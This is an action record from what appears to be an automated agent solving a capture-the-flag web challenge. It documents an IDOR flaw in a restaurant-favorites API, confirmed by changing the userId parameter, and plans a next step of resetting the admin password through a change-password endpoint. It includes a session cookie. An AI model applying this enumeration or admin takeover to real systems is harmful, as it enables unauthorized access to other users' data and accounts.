# Action Call Record

## Action

- Name: output_evidence
- Human Readable Thought: IDOR确认但favorites无flag，输出证据后收口

## Params

```json
{"@action":"output_evidence","evidence":"## IDOR确认 - 收藏餐厅接口越权读取\n\n**端点**: `GET /api/get_favorite_restaurants.php?userId={id}`\n**认证凭据**: `PHPSESSID=c99fu2pk5c1h8mn81n3urn0q6g` (testuser1, userId=13)\n\n### 测试结果\n\n| userId | 响应状态 | username | 数据内容 | flag |\n|--------|----------|----------|----------|------|\n| 0 | 200 | - | `{\"success\":false,\"message\":\"No favorite restaurants found\"}` | 无 |\n| 1 | 200 | `not_that_easy` | 8个餐厅: Pizza Place, Sushi World, Burger Joint, Pasta House, Taco Stand, BBQ Spot, Salad Bar, Dessert Shop | 无 |\n| 2 | 200 | `user1` | 3个餐厅: Pizza Place, Sushi World, Burger Joint | 无 |\n| 13 | 200 | `testuser1` | 自己的数据（基线） | 无 |\n\n### 结论\n\n- **IDOR漏洞已确认**: 低权限用户可通过篡改userId参数读取任意用户的收藏餐厅数据，服务端未校验session与userId归属关系。\n- **flag不在此接口**: userId=1的username为\"not_that_easy\"，明确暗示flag不在favorites数据中。\n- **下一步攻击路径**: 应转向 `POST /api/change_password.php`（同样含userId参数），通过重置admin密码后登录获取flag。","human_readable_thought":"IDOR确认但favorites无flag，输出证据后收口","identifier":"evidence_idor_favorites_no_flag","next_movements":[{"content":"收藏餐厅接口IDOR越权读取 - IDOR确认，无flag，username='not_that_easy'暗示flag在密码修改路径","id":"idor_favorites_exploit","op":"done"}]}
```

